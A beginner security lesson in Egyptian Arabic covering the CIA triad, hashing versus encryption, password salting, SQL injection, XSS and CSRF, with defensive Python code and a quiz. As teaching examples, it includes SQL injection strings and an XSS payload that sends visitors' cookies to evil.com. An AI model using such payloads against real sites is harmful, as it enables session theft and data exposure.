---
title: "أساسيات الأمان"
level: "L5"
weight: 10
date: 2026-12-09
tags: ["security"]
description: "الأمان مش خاصية بتضيفها في الآخر. هو تفكير في كل قرار: مين يقدر يشوف إيه، وإيه اللي بيحصل لو حد خد المفتاح."
---

{{< learn >}}
- تفهم الثلاثية: السرية، السلامة، التوفر.
- تعرف يعني إيه Hashing وEncryption والفرق بينهم.
- تفهم أشهر الهجمات: SQL Injection، XSS، CSRF.
- تعرف إزاي تحمي تطبيق: المدخلات، الصلاحيات، والأسرار.
{{< /learn >}}

{{< prereq >}}
درس الشبكات ودرس HTTP.
{{< /prereq >}}

## المشكلة

تطبيقك بيشتغل تمام، وفيه صفحة بتعرض تعليقات المستخدمين. حد كتب تعليق فيه `<script>`، وكل زائر اتفتحت له نافذة بتسرق الكوكي.

الكود نفسه مكنش فيه باج. المشكلة إنك وثقت في مدخلات المستخدم.

## محاولتك الأولى

بتخزّن الباسورد زي ما هو في الداتابيز، وبتخلي الـ SQL يتجمع بالنص:

```python
query = "SELECT * FROM users WHERE email = '" + email + "'"
```

حد كتب في الإيميل: `' OR '1'='1`. الاستعلام رجع كل المستخدمين. ده SQL Injection.

الحل: Parameterized Queries أول حاجة. حماية المدخلات تاني حاجة.

## التشبيه

تخيل إنك بتبني بيت. الأمان مش باب حديد بس. هو أساس، وشبابيك، وسور، وإنارة.

لو حطيت باب حديد على بيت من غير أساس، البيت واقع. لو حطيت أساس قوي وباب خشب، حد هيدخل.

الأمان طبقات، وكل طبقة بتحمي حاجة.

**فين التشبيه بيقف؟** البيت بيحمي من اللي برة. التطبيق محتاج يحمي من اللي جوه كمان (مستخدم عادي بيحاول يبقى أدمن).

## الرسمة

```text
CIA Triad:

  Confidentiality (السرية): محدش يشوف اللي مش من حقه
  Integrity (السلامة): محدش يغيّر البيانات
  Availability (التوفر): الخدمة شغالة وقت الحاجة

      Confidentiality
          /\
         /  \
        /    \
   Integrity--Availability

مثال:
  السرية: تشفير الاتصال (HTTPS)
  السلامة: توقيع البيانات (Hash، Digital Signature)
  التوفر: نسخ احتياطي، وتوزيع الحمل
```

## التتبع بالإيد

**Hashing vs Encryption:**

```text
Hashing:
  "password123" → [SHA-256] → "ef92b778..."
  اتجاه واحد. مفيش رجوع.

Encryption:
  "password123" → [AES] → "U2FsdGVkX1..."
  اتجاهين. بالمفتاح، بترجع.

الباسورد بيتخزن Hash، مش مشفر.
عشان تتأكد، بتحسب الـ Hash للمدخل وتقارنه.
```

**أشهر الهجمات والحل:**

| الهجمة | الفكرة | الحل |
|---|---|---|
| SQL Injection | كود SQL في المدخلات | Parameterized Queries |
| XSS | سكريبت في تعليق بيتنفذ | Escape/Template Engine |
| CSRF | طلب باسم المستخدم من موقع تاني | CSRF Token، SameSite Cookie |
| Brute Force | تجربة باسوردات | Rate Limit، قفل مؤقت |
| MITM | اعتراض الاتصال | HTTPS/TLS |

**مثال SQL Injection:**

```text
الكود الغلط:
  "SELECT * FROM users WHERE id = " + user_id

المدخل: 1 OR 1=1
النتيجة:
  SELECT * FROM users WHERE id = 1 OR 1=1
  → كل الصفوف

الكود الصح:
  cursor.execute("SELECT * FROM users WHERE id = ?", (user_id,))
  → الداتابيز بتعتبر 1 OR 1=1 نص، مش كود
```

**مثال XSS:**

```text
comment = "<script>fetch('http://evil.com?c=' + document.cookie)</script>"

لو الصفحة طبعت التعليق زي ما هو، السكريبت بيتنفذ في متصفح كل زائر.

الحل: Escape
  < → &lt;
  > → &gt;
  → المتصفح بيعرضه نص، مش كود
```

**الباسوردات:**

```text
غلط:
  md5(password)
  → سريع جداً، والـ Rainbow Table بتلاقيه

صح:
  bcrypt / argon2 / scrypt
  → بطيء عمداً، وفيه salt
```

**الـ Salt:** قيمة عشوائية بتتضاف لكل باسورد قبل الـ Hash. عشان لو اتنين ليهم نفس الباسورد، الـ Hash بيبقى مختلف، والـ Rainbow Table بتبقى مش مفيدة.

## المعنى العلمي

**الـ Authentication vs Authorization:**

- **Authentication:** مين إنت؟ (تسجيل دخول)
- **Authorization:** إيه المسموح لك؟ (صلاحيات)

الخلط بينهم هو أشهر ثغرة: مستخدم مسجّل بيقدر يشوف بيانات مستخدم تاني، لأن الكود بيتأكد إنه مسجّل بس، مش إنه صاحب البيانات.

**مبدأ أقل صلاحية (Least Privilege):** كل جزء من النظام ليه أقل صلاحيات يحتاجها. قاعدة البيانات مالهاش صلاحية تمسح الجداول لو التطبيق مش محتاج ده.

**Defense in Depth:** طبقات. حتى لو طبقة فشلت، التانية بتحمي.

**الأسرار (Secrets):** مفاتيح API، كلمات سر الداتابيز، مفاتيح التشفير. ممنوع تكون في الكود أو Git. بتتحفظ في Environment Variables أو Secret Manager.

**الـ HTTPS:** بيحمي البيانات في الطريق. من غير TLS، أي حد على نفس الشبكة يقدر يقرا الكوكي والباسورد.

{{< warning title="غلطة شائعة: إخفاء الواجهة = أمان" >}}
كتير بيفتكروا إن لو خبّوا زر في الصفحة، محدش هيقدر ينفذ العملية. ده غلط.

لو الـ API بيقبل الطلب، أي حد عنده أدوات (Postman، curl) هيبعته، حتى لو الزر مش موجود.

القاعدة: التحقق دايماً في السيرفر. أي تحقق في المتصفح هو تجربة استخدام، مش أمان. وأي endpoint بيغيّر بيانات لازم يتأكد من الصلاحية بنفسه.
{{< /warning >}}

## كود

```python
import hashlib
import hmac
import secrets
import sqlite3


def hash_password(password, salt=None):
    if salt is None:
        salt = secrets.token_hex(16)
    digest = hashlib.pbkdf2_hmac(
        "sha256", password.encode("utf-8"), salt.encode("utf-8"), 200_000
    )
    return f"{salt}${digest.hex()}"


def verify_password(password, stored):
    salt, expected = stored.split("$", 1)
    candidate = hashlib.pbkdf2_hmac(
        "sha256", password.encode("utf-8"), salt.encode("utf-8"), 200_000
    ).hex()
    return hmac.compare_digest(candidate, expected)


def safe_query(connection, email):
    cursor = connection.cursor()
    cursor.execute("SELECT id, email FROM users WHERE email = ?", (email,))
    return cursor.fetchall()


def unsafe_query_preview(email):
    return "SELECT id FROM users WHERE email = '" + email + "'"


def escape_html(text):
    table = {"&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;"}
    return "".join(table.get(char, char) for char in text)


def sign_message(message, key):
    return hmac.new(key.encode("utf-8"), message.encode("utf-8"), hashlib.sha256).hexdigest()


def verify_message(message, signature, key):
    expected = sign_message(message, key)
    return hmac.compare_digest(expected, signature)


stored = hash_password("كلمه السر 123")
print(stored[:40] + "...")
print(verify_password("كلمه السر 123", stored))
print(verify_password("غلط", stored))

connection = sqlite3.connect(":memory:")
connection.execute("CREATE TABLE users (id INTEGER, email TEXT)")
connection.execute("INSERT INTO users VALUES (1, 'a@example.com')")
print(safe_query(connection, "' OR '1'='1"))
connection.close()

print(escape_html("<script>alert(1)</script>"))

signature = sign_message("transfer=100", "secret-key")
print(signature)
print(verify_message("transfer=1000", signature, "secret-key"))
```

`hash_password` بتستخدم PBKDF2 بـ 200 ألف تكرار. ده بطيء عمداً، عشان كل محاولة تخمين تكلّف وقت.

`hmac.compare_digest` بتقارن في وقت ثابت، عشان تمنع Timing Attack (اللي بيستنتج البايت الصح من فرق الزمن).

`safe_query` بتبعت الإيميل كـ parameter، فالداتابيز بتعتبره قيمة، مش جزء من الكود.

## التعقيد

| العملية | الزمن |
|---|---|
| Hash (SHA-256) | ميكروثانية |
| Hash (bcrypt، cost 12) | ~250 مللي ثانية |
| PBKDF2 (200k) | ~100 مللي ثانية |
| AES-256 | ~نانوثانية لكل بايت |

البطء في الباسورد مطلوب. البطء في التشفير العادي مش مطلوب.

## تمارين

**سهل:** جرّب `escape_html` على `<b>مرحبا</b>`، وشوف النتيجة.

**متوسط:** نفّذ Rate Limiter بسيط: أقصى 5 محاولات دخول في الدقيقة لكل IP.

**تحدي:** راجع تطبيق صغير عندك، ودوّر على: أسرار في الكود، استعلامات بتتجمع بالنص، وصلاحيات مفتوحة.

## بنستخدمه فين في الشغل

- بناء APIs آمنة.
- مراجعة كود قبل النشر.
- تصميم نظام تسجيل دخول.
- حماية بيانات المستخدمين.
- التعامل مع المدفوعات (PCI).
- الاستجابة لحوادث الاختراق.

{{< bit state="thinking" >}}
سؤال يفرّقك: ليه بنستخدم bcrypt أو argon2 بدل SHA-256 للباسوردات؟ لأن SHA-256 سريع جداً، والـ GPU يقدر يحسب مليارات في الثانية. bcrypt بطيء ومصمم يكون بطيء، وكمان بيستخدم ذاكرة، فالـ GPU مش بيستفيد بنفس المقدار. الهدف هو إن كل محاولة تخمين تكلّف وقت حقيقي.
{{< /bit >}}

{{< quiz title="كويز الدرس" >}}
<div class="quiz__item" data-answer="2">
<p class="quiz__question">الباسورد بيتخزن إزاي؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc1" value="1"><span>نص عادي</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc1" value="2"><span>Hash مع Salt</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc1" value="3"><span>مشفر بمفتاح في الكود</span></label>
</div>
<p class="quiz__explain">اتجاه واحد.</p>
</div>

<div class="quiz__item" data-answer="1">
<p class="quiz__question">SQL Injection بتتمنع بإيه؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc2" value="1"><span>Parameterized Queries</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc2" value="2"><span>إخفاء الفورم</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc2" value="3"><span>تشفير البيانات</span></label>
</div>
<p class="quiz__explain">المدخل بيبقى قيمة مش كود.</p>
</div>

<div class="quiz__item" data-answer="3">
<p class="quiz__question">XSS بتستغل إيه؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc3" value="1"><span>الداتابيز</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc3" value="2"><span>الشبكة</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc3" value="3"><span>طباعة مدخلات المستخدم ككود في الصفحة</span></label>
</div>
<p class="quiz__explain">الحل Escape.</p>
</div>

<div class="quiz__item" data-answer="2">
<p class="quiz__question">Authentication vs Authorization؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc4" value="1"><span>نفس الحاجة</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc4" value="2"><span>الأول مين إنت، التاني إيه المسموح</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc4" value="3"><span>التاني بيسبق الأول</span></label>
</div>
<p class="quiz__explain">هوية، وبعدها صلاحية.</p>
</div>

<div class="quiz__item" data-answer="1">
<p class="quiz__question">التحقق من الصلاحية لازم يكون فين؟</p>
<div class="quiz__options">
<label class="quiz__option" data-value="1"><input type="radio" name="sc5" value="1"><span>في السيرفر</span></label>
<label class="quiz__option" data-value="2"><input type="radio" name="sc5" value="2"><span>في المتصفح</span></label>
<label class="quiz__option" data-value="3"><input type="radio" name="sc5" value="3"><span>في الـ CSS</span></label>
</div>
<p class="quiz__explain">المتصفح بيتهيّأ، مش بيحمي.</p>
</div>
{{< /quiz >}}

{{< project title="مشروع صغير: تدقيق أمني" >}}
اعمل قائمة تدقيق (Checklist) أمني لتطبيق صغير، وطبّقها.

**معايير النجاح:**
- تخزين باسورد آمن (تدفق + salt).
- كل الاستعلامات Parameterized.
- Escape لكل مخرجات المستخدم.
- Rate Limit على تسجيل الدخول.
- الأسرار في Environment Variables مش في الكود.
- تقرير بكل ثغرة لقيتها وإصلاحها.

**تحدي إضافي:** نفّذ CSRF Token، واختبر إن الطلب من موقع تاني بيتم رفضه.
{{< /project >}}

{{< interview title="سؤال انترفيو" >}}
**السؤال:** إيه الفرق بين Hashing والتشفير؟

**الإجابة:** التشفير اتجاهين: بتشفّر بمفتاح، وتفك بالمفتاح. الـ Hashing اتجاه واحد: بتحسب بصمة، ومش بترجع الأصل. الباسوردات بتتخزن Hash لأنك مش محتاج ترجّعها، محتاج بس تتأكد إن المدخل بيدي نفس البصمة.

اللي بيفرّقك: إنك تذكر الـ Salt (عشان يمنع Rainbow Tables)، وإنك تستخدم خوارزمية بطيئة عمداً (bcrypt، argon2) عشان Brute Force يبقى مكلف.
{{< /interview >}}

{{< summary >}}
- CIA: سرية، سلامة، توفر.
- Hash للباسورد، Encryption للبيانات في الطريق.
- Parameterized Queries، Escape، CSRF Token.
- التحقق دايماً في السيرفر.
{{< /summary >}}

{{< again >}}
تخيل إنك بتحفظ فلوس في بيت. مش باب حديد بس. فيه خزنة، وسور، وكلب، وكاميرا. كل طبقة بتحمي حاجة. لو الكلب نايم، السور لسه. الأمان كده: طبقات.
{{< /again >}}

{{< grandma >}}
زي ما تخبّي مفتاح البيت. مش بتحطه تحت السجادة، لأن أي حد هيلاقيه. بتحطه في مكان محدش يعرفه، وبتقول للي محتاج بس. السر كده: مش في مكان ظاهر.
{{< /grandma >}}
